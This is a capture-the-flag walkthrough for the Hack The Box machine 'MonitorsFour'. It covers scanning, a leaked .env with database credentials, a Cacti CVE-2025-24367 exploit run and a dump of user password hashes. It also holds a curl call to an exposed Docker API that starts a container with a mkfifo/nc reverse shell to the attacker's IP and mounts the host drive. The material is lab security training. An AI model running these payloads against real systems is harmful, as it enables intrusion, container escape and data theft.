---
title: 'HTB MonitorsFour: Windows AD Machine Writeup'
description: 'HTB MonitorsFour writeup: rustscan/nmap, Cacti CVE-2025-24367 exploitation, subdomain enumeration, MariaDB and Docker API abuse, container escape and final shell.'
date: 2025-12-07
last_modified_at: 2025-12-07
categories:
- Walkthroughs
tags:
- htb
- walkthrough
- windows
- active-directory
- cve-2025-24367
- cacti
- mariadb
- docker-api
- privesc
- easy
author: Nab6eel
layout: post
image: /assets/img/posts/monitorsfour/cover.png
target_type: Machine
os: Windows
difficulty: Easy
---

# Enumeration

## Rustscan

```
 rustscan -a 10.10.11.98 -- -sCV -T4 -A
```

```
Open 10.10.11.98:80
Open 10.10.11.98:598
```

## Nmap

```
PORT     STATE SERVICE REASON          VERSION
80/tcp   open  http    syn-ack ttl 127 nginx
|_http-favicon: Unknown favicon MD5: 889DCABDC39A9126364F6A675AA4167D
|_http-title: MonitorsFour - Networking Solutions
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
| http-methods:
|_  Supported Methods: GET
5985/tcp open  http    syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022 (87%)
OS CPE: cpe:/o:microsoft:windows_server_2022
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Microsoft Windows Server 2022 (87%)
No exact OS matches for host (test conditions non-ideal).
TCP/IP fingerprint:
SCAN(V=7.95%E=4%D=12/7%OT=80%CT=%CU=%PV=Y%DS=2%DC=T%G=N%TM=6934806F%P=x86_64-pc-linux-gnu)
SEQ(SP=103%GCD=1%ISR=109%TS=A)
SEQ(SP=104%GCD=1%ISR=10B%II=I%TS=A)
OPS(O1=M442NW8ST11%O2=M442NW8ST11%O3=M442NW8NNT11%O4=M442NW8ST11%O5=M442NW8ST11%O6=M442ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFFF)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M442NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=Y%DFI=N%TG=80%CD=Z)

Uptime guess: 0.009 days (since Sun Dec  7 00:30:26 2025)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=259 (Good luck!)
IP ID Sequence Generation: Busy server or unknown class
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

## Port 80

![MonitorsFour](/assets/img/posts/monitorsfour/image.png)

![MonitorsFour](/assets/img/posts/monitorsfour/image_1.png)

![MonitorsFour](/assets/img/posts/monitorsfour/image_2.png)

```
──(kali㉿kali)-[~/htb/monitorsfour]
└─$ dirsearch -u http://monitorsfour.htb -x 404

[13:06:37] Starting:
[13:06:48] 200 -   97B  - /.env
[13:06:52] 403 -  548B  - /.ht_wsr.txt
[13:06:53] 403 -  548B  - /.htaccess.bak1
[13:06:53] 403 -  548B  - /.htaccess.orig
[13:06:53] 403 -  548B  - /.htaccess.sample
[13:06:53] 403 -  548B  - /.htaccess.save
[13:06:53] 403 -  548B  - /.htaccess_extra
[13:06:53] 403 -  548B  - /.htaccess_orig
[13:06:53] 403 -  548B  - /.htaccess_sc
[13:06:53] 403 -  548B  - /.htaccessOLD
[13:06:53] 403 -  548B  - /.htaccessOLD2
[13:06:53] 403 -  548B  - /.htaccessBAK
[13:06:53] 403 -  548B  - /.htm
[13:06:53] 403 -  548B  - /.html
[13:06:53] 403 -  548B  - /.htpasswd_test
[13:06:53] 403 -  548B  - /.httr-oauth
[13:06:53] 403 -  548B  - /.htpasswds
[13:08:13] 200 -  367B  - /contact
[13:08:17] 403 -  548B  - /controllers/
[13:09:30] 200 -    4KB - /login
[13:10:50] 301 -  162B  - /static  ->  http://monitorsfour.htb/static/
[13:11:07] 200 -   35B  - /user
[13:11:12] 301 -  162B  - /views  ->  http://monitorsfour.htb/views/
```

```
DB_HOST=mariadb
DB_PORT=3306
DB_NAME=monitorsfour_db
DB_USER=monitorsdbuser
DB_PASS=f37p2j8f4t0r
```

![MonitorsFour](/assets/img/posts/monitorsfour/image_3.png)

### Sub Domain Enumeration

```
ffuf -u http://monitorsfour.htb -w ~/SecLists/Discovery/DNS/subdomains-top1million-5000.txt -H "Host:FUZZ.monitorsfour.htb" -mc all -fs 138
```

```
cacti                   [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 325ms]
```

![MonitorsFour](/assets/img/posts/monitorsfour/image_4.png)

![MonitorsFour](/assets/img/posts/monitorsfour/image_5.png)

![MonitorsFour](/assets/img/posts/monitorsfour/image_6.png)

![MonitorsFour](/assets/img/posts/monitorsfour/image_7.png)

- Wonderful1

- admin@monitorsfour.htb

- admin

```
┌──(venv)─(kali㉿kali)-[~/htb/monitorsfour/CVE-2025-24367-Cacti-PoC]
└─$ python3 exploit.py  -u marcus -p wonderful1 -url http://cacti.monitorsfour.htb -i 10.10.14.250 -l 4444
[+] Cacti Instance Found!
[+] Serving HTTP on port 80
[+] Login Successful!
[+] Got graph ID: 226
[i] Created PHP filename: aB4A6.php
[+] Got payload: /bash
[i] Created PHP filename: 5fT1P.php
[+] Hit timeout, looks good for shell, check your listener!
[+] Stopped HTTP server on port 80
```

```
www-data@821fbd6a43fa:/home/marcus$ uname -a
Linux 821fbd6a43fa 6.6.87.2-microsoft-standard-WSL2 #1 SMP PREEMPT_DYNAMIC Thu Jun  5 18:30:46 UTC 2025 x86_64 GNU/Linux
```

```
┌──(kali㉿kali)-[~/htb/monitorsfour]
└─$ nmap 172.18.0.1-3 -sVC -T4
Starting Nmap 7.95 ( https://nmap.org ) at 2025-12-07 15:44 IST
Nmap scan report for 172.18.0.1
Host is up (0.000023s latency).
Not shown: 998 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 10.2p1 Debian 2 (protocol 2.0)
4444/tcp open  krb524?
| fingerprint-strings:
|   DNSStatusRequestTCP:
|     YRZY=ITLD FtJI=wLXx; echo $YRZY$FtJI
|     $YRZY='ITLD'; $FtJI='wLXx'; echo $YRZY$FtJI
|   DNSVersionBindReqTCP:
|     pTpH=wscG bPXn=Njbr; echo $pTpH$bPXn
|     $pTpH='wscG'; $bPXn='Njbr'; echo $pTpH$bPXn
|   GenericLines:
|     EfXq=EBDS Ozfv=NQEf; echo $EfXq$Ozfv
|     $EfXq='EBDS'; $Ozfv='NQEf'; echo $EfXq$Ozfv
|   HTTPOptions:
|     EXlW=crAt EBdy=eFVV; echo $EXlW$EBdy
|     $EXlW='crAt'; $EBdy='eFVV'; echo $EXlW$EBdy
|   Help:
|     TPDP=CIRz eZsC=nYHq; echo $TPDP$eZsC
|     $TPDP='CIRz'; $eZsC='nYHq'; echo $TPDP$eZsC
|   Kerberos:
|     NWuL=AFof KQDe=GRTJ; echo $NWuL$KQDe
|     $NWuL='AFof'; $KQDe='GRTJ'; echo $NWuL$KQDe
|   NULL:
|     InzZ=eisr weKh=Mwys; echo $InzZ$weKh
|     $InzZ='eisr'; $weKh='Mwys'; echo $InzZ$weKh
|   RPCCheck:
|     mNso=qekR hUdR=nFjN; echo $mNso$hUdR
|     $mNso='qekR'; $hUdR='nFjN'; echo $mNso$hUdR
|   RTSPRequest:
|     nzwz=NOAF LZaB=NKzL; echo $nzwz$LZaB
|     $nzwz='NOAF'; $LZaB='NKzL'; echo $nzwz$LZaB
|   SMBProgNeg:
|     emmx=IJEp lYlj=xzyQ; echo $emmx$lYlj
|     $emmx='IJEp'; $lYlj='xzyQ'; echo $emmx$lYlj
|   SSLSessionReq:
|     eanh=cQGF kXtj=neyt; echo $eanh$kXtj
|     $eanh='cQGF'; $kXtj='neyt'; echo $eanh$kXtj
|   SSLv23SessionReq:
|     KZTa=yLRT KhVO=dqnG; echo $KZTa$KhVO
|     $KZTa='yLRT'; $KhVO='dqnG'; echo $KZTa$KhVO
|   TLSSessionReq:
|     XifQ=DKXt pzFA=sNha; echo $XifQ$pzFA
|     $XifQ='DKXt'; $pzFA='sNha'; echo $XifQ$pzFA
|   TerminalServerCookie:
|     NZPV=WNtT ldyT=yobh; echo $NZPV$ldyT
|     $NZPV='WNtT'; $ldyT='yobh'; echo $NZPV$ldyT
|   X11Probe:
|     gfgP=ucGE VFni=xsgW; echo $gfgP$VFni
|_    $gfgP='ucGE'; $VFni='xsgW'; echo $gfgP$VFni
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port4444-TCP:V=7.95%I=7%D=12/7%Time=693553A2%P=x86_64-pc-linux-gnu%r(NU
SF:LL,53,"\x20InzZ=eisr\x20weKh=Mwys;\x20echo\x20\$InzZ\$weKh\n\$InzZ='eis
SF:r';\x20\$weKh='Mwys';\x20echo\x20\$InzZ\$weKh\r\n")%r(SSLSessionReq,53,
SF:"\x20eanh=cQGF\x20kXtj=neyt;\x20echo\x20\$eanh\$kXtj\n\$eanh='cQGF';\x2
SF:0\$kXtj='neyt';\x20echo\x20\$eanh\$kXtj\r\n")%r(TLSSessionReq,53,"\x20X
SF:ifQ=DKXt\x20pzFA=sNha;\x20echo\x20\$XifQ\$pzFA\n\$XifQ='DKXt';\x20\$pzF
SF:A='sNha';\x20echo\x20\$XifQ\$pzFA\r\n")%r(SSLv23SessionReq,53,"\x20KZTa
SF:=yLRT\x20KhVO=dqnG;\x20echo\x20\$KZTa\$KhVO\n\$KZTa='yLRT';\x20\$KhVO='
SF:dqnG';\x20echo\x20\$KZTa\$KhVO\r\n")%r(GenericLines,53,"\x20EfXq=EBDS\x
SF:20Ozfv=NQEf;\x20echo\x20\$EfXq\$Ozfv\n\$EfXq='EBDS';\x20\$Ozfv='NQEf';\
SF:x20echo\x20\$EfXq\$Ozfv\r\n")%r(HTTPOptions,53,"\x20EXlW=crAt\x20EBdy=e
SF:FVV;\x20echo\x20\$EXlW\$EBdy\n\$EXlW='crAt';\x20\$EBdy='eFVV';\x20echo\
SF:x20\$EXlW\$EBdy\r\n")%r(RTSPRequest,53,"\x20nzwz=NOAF\x20LZaB=NKzL;\x20
SF:echo\x20\$nzwz\$LZaB\n\$nzwz='NOAF';\x20\$LZaB='NKzL';\x20echo\x20\$nzw
SF:z\$LZaB\r\n")%r(RPCCheck,53,"\x20mNso=qekR\x20hUdR=nFjN;\x20echo\x20\$m
SF:Nso\$hUdR\n\$mNso='qekR';\x20\$hUdR='nFjN';\x20echo\x20\$mNso\$hUdR\r\n
SF:")%r(DNSVersionBindReqTCP,53,"\x20pTpH=wscG\x20bPXn=Njbr;\x20echo\x20\$
SF:pTpH\$bPXn\n\$pTpH='wscG';\x20\$bPXn='Njbr';\x20echo\x20\$pTpH\$bPXn\r\
SF:n")%r(DNSStatusRequestTCP,53,"\x20YRZY=ITLD\x20FtJI=wLXx;\x20echo\x20\$
SF:YRZY\$FtJI\n\$YRZY='ITLD';\x20\$FtJI='wLXx';\x20echo\x20\$YRZY\$FtJI\r\
SF:n")%r(Help,53,"\x20TPDP=CIRz\x20eZsC=nYHq;\x20echo\x20\$TPDP\$eZsC\n\$T
SF:PDP='CIRz';\x20\$eZsC='nYHq';\x20echo\x20\$TPDP\$eZsC\r\n")%r(TerminalS
SF:erverCookie,53,"\x20NZPV=WNtT\x20ldyT=yobh;\x20echo\x20\$NZPV\$ldyT\n\$
SF:NZPV='WNtT';\x20\$ldyT='yobh';\x20echo\x20\$NZPV\$ldyT\r\n")%r(Kerberos
SF:,53,"\x20NWuL=AFof\x20KQDe=GRTJ;\x20echo\x20\$NWuL\$KQDe\n\$NWuL='AFof'
SF:;\x20\$KQDe='GRTJ';\x20echo\x20\$NWuL\$KQDe\r\n")%r(SMBProgNeg,53,"\x20
SF:emmx=IJEp\x20lYlj=xzyQ;\x20echo\x20\$emmx\$lYlj\n\$emmx='IJEp';\x20\$lY
SF:lj='xzyQ';\x20echo\x20\$emmx\$lYlj\r\n")%r(X11Probe,53,"\x20gfgP=ucGE\x
SF:20VFni=xsgW;\x20echo\x20\$gfgP\$VFni\n\$gfgP='ucGE';\x20\$VFni='xsgW';\
SF:x20echo\x20\$gfgP\$VFni\r\n");
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Nmap scan report for 172.18.0.2
Host is up (0.35s latency).
Not shown: 999 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
3306/tcp open  mysql   MariaDB 11.4.8
|_ssl-date: TLS randomness does not represent time
| mysql-info:
|   Protocol: 10
|   Version: 11.4.8-MariaDB-ubu2404
|   Thread ID: 1850
|   Capabilities flags: 65534
|   Some Capabilities: SupportsLoadDataLocal, LongColumnFlag, Speaks41ProtocolOld, DontAllowDatabaseTableColumn, ConnectWithDatabase, IgnoreSpaceBeforeParenthesis, SupportsTransactions, ODBCClient, InteractiveClient, Speaks41ProtocolNew, SwitchToSSLAfterHandshake, SupportsCompression, IgnoreSigpipes, Support41Auth, FoundRows, SupportsMultipleStatments, SupportsMultipleResults, SupportsAuthPlugins
|   Status: Autocommit
|   Salt: q2A2v~726W39dkmc)AH)
|_  Auth Plugin Name: mysql_native_password
| ssl-cert: Subject: commonName=MariaDB Server
| Not valid before: 2025-12-07T08:08:12
|_Not valid after:  2035-12-05T08:08:12

Nmap scan report for 172.18.0.3
Host is up (0.36s latency).
Not shown: 998 closed tcp ports (reset)
PORT     STATE SERVICE     VERSION
80/tcp   open  http        nginx
|_http-title: Did not follow redirect to http://monitorsfour.htb/
9000/tcp open  cslistener?

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 3 IP addresses (3 hosts up) scanned in 248.05 seconds
```

```
┌──(kali㉿kali)-[~/htb/monitorsfour]
└─$ mysql -h 172.18.0.2 -u monitorsdbuser -p
Enter password:
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 1979
Server version: 11.4.8-MariaDB-ubu2404 mariadb.org binary distribution

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| monitorsfour_db    |
+--------------------+
2 rows in set (0.332 sec)

MariaDB [(none)]> use monitorfour_db
ERROR 1044 (42000): Access denied for user 'monitorsdbuser'@'%' to database 'monitorfour_db'
MariaDB [(none)]> use monitorfour_db;
ERROR 1044 (42000): Access denied for user 'monitorsdbuser'@'%' to database 'monitorfour_db'
MariaDB [(none)]> use monitorsfour_db;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
MariaDB [monitorsfour_db]> show tables;
+---------------------------+
| Tables_in_monitorsfour_db |
+---------------------------+
| changelog                 |
| customers                 |
| invoice_tasks             |
| invoices                  |
| tasks                     |
| users                     |
+---------------------------+
6 rows in set (0.306 sec)

MariaDB [monitorsfour_db]> select * from users;
+----+-----------+----------------------------+----------------------------------+------------+--------------------+-------------------+-----------------------+------------+------------+-------------+
| id | username  | email                      | password                         | role       | token              | name              | position              | dob        | start_date | salary      |
+----+-----------+----------------------------+----------------------------------+------------+--------------------+-------------------+-----------------------+------------+------------+-------------+
|  2 | admin     | admin@monitorsfour.htb     | 56b32eb43e6f15395f6c46c1c9e1cd36 | super user | d7f475026a909a914f | Marcus Higgins    | System Administrator  | 1978-04-26 | 2021-01-12 |   320800.00 |
|  5 | mwatson   | mwatson@monitorsfour.htb   | 69196959c16b26ef00b77d82cf6eb169 | user       | 0e543210987654321  | Michael Watson    | Website Administrator | 1985-02-15 | 2021-05-11 |    75000.00 |
|  6 | janderson | janderson@monitorsfour.htb | 2a22dcf99190c322d974c8df5ba3256b | user       | 0e999999999999999  | Jennifer Anderson | Network Engineer      | 1990-07-16 | 2021-06-20 |    68000.00 |
|  7 | dthompson | dthompson@monitorsfour.htb | 8d4a7e7fd08555133e056d9aacb1e519 | user       | 0e111111111111111  | David Thompson    | Database Manager      | 1982-11-23 | 2022-09-15 |    83000.00 |
| 10 | asd       | sad@sad                    | 7815696ecbf1c96e6894b779456d330e | user       | NULL               | asd               | asd                   | 1999-10-10 | 2002-10-10 | 10101000.00 |
| 11 | qwe       | qwe@q.q                    | 76d80224611fc919a5d54f0ff9fba446 | admin      | NULL               | qwe               | qwe                   | 1999-11-11 | 2022-11-11 |   100000.00 |
+----+-----------+----------------------------+----------------------------------+------------+--------------------+-------------------+-----------------------+------------+------------+-------------+
6 rows in set (0.310 sec)
```

https://blog.qwertysecurity.com/Articles/blog3

```
curl -X POST -H "Content-Type: application/json" \
-d '{"Image":"alpine","Cmd":["/bin/sh","-c","rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.250 5555 >/tmp/f"],"HostConfig":{"Binds":["/mnt/host/c:/host_root"]}}' \
http://192.168.65.7:2375/containers/create > create.json

cid=$(cut -d'"' -f4 create.json)

curl -X POST http://192.168.65.7:2375/containers/$cid/start
```

```
┌──(kali㉿kali)-[~/htb/monitorsfour]
└─$ penelope -p 5555
[+] Listening for reverse shells on 0.0.0.0:5555 →  127.0.0.1 • 192.168.142.200 • 172.17.0.1 • 172.18.0.1 • 10.10.14.250
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] Got reverse shell from 78220799c931~10.10.11.98-Linux-x86_64 😍 Assigned SessionID <1>
[+] Attempting to upgrade shell to PTY...
[!] Cannot upgrade shell with the available binaries...

  1) Upload https://raw.githubusercontent.com/andrew-d/static-binaries/master/binaries/linux/x86_64/socat
  2) Upload local socat binary
  3) Specify remote socat binary path
  4) None of the above

[?] Select action: 1
[•] Download URL: https://raw.githubusercontent.com/andrew-d/static-binaries/master/binaries/linux/x86_64/socat
 ⤷ [########################################] 100% (366.4 KBytes/366.4 KBytes) | Elapsed 0:00:00
[+] Upload OK /var/tmp/socat

[!] Python agent cannot be deployed. I need to maintain at least one Raw session to handle the PTY
[+] Attempting to spawn a reverse shell on 10.10.14.250:5555
[-] Failed spawning new session
[+] Interacting with session [1], Shell Type: Raw, Menu key: Ctrl-C
[+] Logging to /home/kali/.penelope/sessions/78220799c931~10.10.11.98-Linux-x86_64/2025_12_07-17_22_08-043.log 📜
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
[+] Got reverse shell from 78220799c931~10.10.11.98-Linux-x86_64 😍 Assigned SessionID <2>
[?] Select action: / # id
uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)
/ # ls -la
total 68
drwxr-xr-x    1 root     root          4096 Dec  7 11:52 .
drwxr-xr-x    1 root     root          4096 Dec  7 11:52 ..
-rwxr-xr-x    1 root     root             0 Dec  7 11:52 .dockerenv
drwxr-xr-x    2 root     root          4096 Oct  8 09:28 bin
drwxr-xr-x    5 root     root           340 Dec  7 11:52 dev
drwxr-xr-x    1 root     root          4096 Dec  7 11:52 etc
drwxr-xr-x    2 root     root          4096 Oct  8 09:28 home
drwxrwxrwx    1 root     root          4096 Dec  7 11:41 host_root
drwxr-xr-x    6 root     root          4096 Oct  8 09:28 lib
drwxr-xr-x    5 root     root          4096 Oct  8 09:28 media
drwxr-xr-x    2 root     root          4096 Oct  8 09:28 mnt
drwxr-xr-x    2 root     root          4096 Oct  8 09:28 opt
dr-xr-xr-x  246 root     root             0 Dec  7 11:52 proc
drwx------    2 root     root          4096 Oct  8 09:28 root
drwxr-xr-x    3 root     root          4096 Oct  8 09:28 run
drwxr-xr-x    2 root     root          4096 Oct  8 09:28 sbin
drwxr-xr-x    2 root     root          4096 Oct  8 09:28 srv
dr-xr-xr-x   13 root     root             0 Dec  7 10:52 sys
drwxrwxrwt    1 root     root          4096 Dec  7 11:52 tmp
drwxr-xr-x    7 root     root          4096 Oct  8 09:28 usr
drwxr-xr-x    1 root     root          4096 Oct  8 09:28 var
/ # cd host_root
/host_root # ls
ls: ./DumpStack.log.tmp: Permission denied
ls: ./pagefile.sys: Permission denied
$RECYCLE.BIN
$WinREAgent
Documents and Settings
PerfLogs
Program Files
Program Files (x86)
ProgramData
Recovery
System Volume Information
Users
Windows
Windows.old
inetpub
pwn.txt
/host_root # cd Users?administrator
/bin/sh: cd: can't cd to Users?administrator: No such file or directory
/host_root # cd Users/Administrator
/host_root/Users/Administrator # cd Desktop
/host_root/Users/Administrator/Desktop # ls -la
total 0
drwxrwxrwx    1 root     root          4096 Nov 10 17:54 .
drwxrwxrwx    1 root     root          4096 Nov  3 12:05 ..
-rwxrwxrwx    1 root     root           282 Mar 24  2025 desktop.ini
-r-xr-xr-x    1 root     root            34 Dec  7 08:06 root.txt
/host_root/Users/Administrator/Desktop # cat root.txt
```

Summary:

- Cacti CVE-2025-24367 was used to gain a shell as www-data on the container.

From there the container reached MariaDB and the Docker API at 192.168.65.7:2375, which allowed a privileged container escape to the host and a final shell.
